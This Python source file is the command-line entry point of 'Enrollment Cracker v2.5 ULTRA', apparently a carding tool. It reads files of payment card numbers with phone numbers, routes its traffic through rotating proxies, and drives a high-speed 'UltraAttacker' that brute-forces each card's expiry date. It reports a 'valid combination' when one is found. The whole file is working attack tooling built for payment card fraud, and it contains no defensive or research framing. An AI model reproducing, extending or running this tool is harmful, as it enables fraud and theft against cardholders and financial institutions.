#!/usr/bin/env python3
# enrollment_cracker/main_v25.py
"""
Enrollment Cracker v2.5 ULTRA - Main Entry Point
HTTP/2 High-Performance Edition

Usage:
    python main_v25.py --file cards.txt --direct --audit
    
Features:
    - HTTP/2 multiplexing
    - 500+ req/s per process
    - 10,000 connection pool
    - 2s aggressive timeout
"""

import asyncio
import argparse
import sys
import os
from pathlib import Path

# Ensure UTF-8 output on Windows
if sys.platform == 'win32':
    try:
        sys.stdout.reconfigure(encoding='utf-8', errors='replace')
        sys.stderr.reconfigure(encoding='utf-8', errors='replace')
    except AttributeError:
        # Fallback for older python versions if any
        pass

from attacker_v25 import UltraAttacker
from utils import C, print_banner
from config import CONCURRENCY
from proxy_manager import ProxyManager
from system_monitor import SystemMonitor
from logger import clear_logs


def load_cards_file(filepath: str) -> list:
    """Load cards from file."""
    cards = []
    if not os.path.exists(filepath):
        return cards
    
    with open(filepath, 'r') as f:
        for line in f:
            line = line.strip()
            if not line or line.startswith('#'):
                continue
            
            parts = line.split(':')
            if len(parts) >= 2:
                card, phone = parts[0].strip(), parts[1].strip()
                expiry = parts[2].strip() if len(parts) >= 3 else None
                
                if len(card) >= 16 and len(phone) >= 10:
                    cards.append({'card': card, 'phone': phone, 'expiry': expiry})
    
    return cards


async def main():
    """Main entry point."""
    parser = argparse.ArgumentParser(
        description='Enrollment Cracker v2.5 ULTRA - HTTP/2 Edition'
    )
    parser.add_argument('--file', required=True, help='Cards file (card:phone[:expiry])')
    parser.add_argument('--direct', action='store_true', help='Direct mode (no proxies)')
    parser.add_argument('--audit', action='store_true', help='Audit mode (verbose)')
    
    args = parser.parse_args()
    
    # Print banner
    print_banner()
    print(f"\n  {C.CYAN}{C.BOLD}═══════════════════════════════════════════════════{C.RESET}")
    print(f"  {C.CYAN}{C.BOLD}   ENROLLMENT CRACKER v2.5 ULTRA - HTTP/2 EDITION  {C.RESET}")
    print(f"  {C.CYAN}{C.BOLD}═══════════════════════════════════════════════════{C.RESET}\n")
    
    # Load cards
    cards = load_cards_file(args.file)
    if not cards:
        print(f"  {C.RED}✗ No valid cards found in {args.file}{C.RESET}")
        return
    
    print(f"  {C.GREEN}✓ Loaded {len(cards)} card(s) from {args.file}{C.RESET}")
    print(f"  {C.CYAN}⚡ HTTP/2 Mode: ENABLED{C.RESET}")
    print(f"  {C.CYAN}⚡ Connection Pool: 10,000{C.RESET}")
    print(f"  {C.CYAN}⚡ Timeout: 2s (aggressive){C.RESET}")
    print(f"  {C.CYAN}⚡ Concurrency: {CONCURRENCY}{C.RESET}")
    print()
    
    # Create attacker
    proxy_manager = None
    if not args.direct:
        print(f"  {C.CYAN}🌐 Initializing Proxy Manager...{C.RESET}")
        proxy_manager = ProxyManager()
        asyncio.create_task(proxy_manager.start_with_minimum())
        print(f"  {C.CYAN}🖥️ Starting System Monitor...{C.RESET}")
        monitor = SystemMonitor()
        monitor.start() # SystemMonitor uses threading, so direct call is fine or create_task if it was async
        
        # Wait for some proxies
        print(f"  {C.YELLOW}⏳ Waiting for working proxies...{C.RESET}")
        while len(proxy_manager.working_proxies) < 1:
            await asyncio.sleep(1)
            print(f"\r  {C.YELLOW}⏳ Working Proxies: {len(proxy_manager.working_proxies)}{C.RESET}", end="")
        print(f"\n  {C.GREEN}✓ Proxy system ready!{C.RESET}")

    attacker = UltraAttacker(
        direct_mode=args.direct,
        audit_mode=args.audit,
        proxy_manager=proxy_manager
    )
    
    try:
        if not args.direct:
            clear_logs()
            
        for idx, card_data in enumerate(cards, 1):
            card = card_data['card']
            phone = card_data['phone']
            expiry = card_data.get('expiry') or '**/**'
            
            print(f"  {C.BOLD}[{idx}/{len(cards)}] Testing Card: {card[:6]}...{card[-4:]}{C.RESET}")
            print(f"  {C.CYAN}Phone Mask: {phone}{C.RESET}")
            print(f"  {C.CYAN}Expiry Mask: {expiry}{C.RESET}\n")
            
            await attacker.start_discovery(phone, card, expiry)
            
            if attacker.found_valid_data:
                print(f"\n  {C.GREEN}{C.BOLD}✓ Valid combination found!{C.RESET}")
                print(f"  {C.GREEN}Expiry: {attacker.found_expiry}{C.RESET}\n")
            else:
                print(f"\n  {C.YELLOW}No valid combination found for this card.{C.RESET}\n")
    
    except KeyboardInterrupt:
        print(f"\n  {C.YELLOW}⚠ Attack interrupted by user{C.RESET}")
    
    finally:
        await attacker.cleanup()
        if proxy_manager:
            await proxy_manager.stop()
        print(f"\n  {C.CYAN}✓ Cleanup completed{C.RESET}")


if __name__ == '__main__':
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        print(f"\n  {C.YELLOW}Exiting...{C.RESET}")
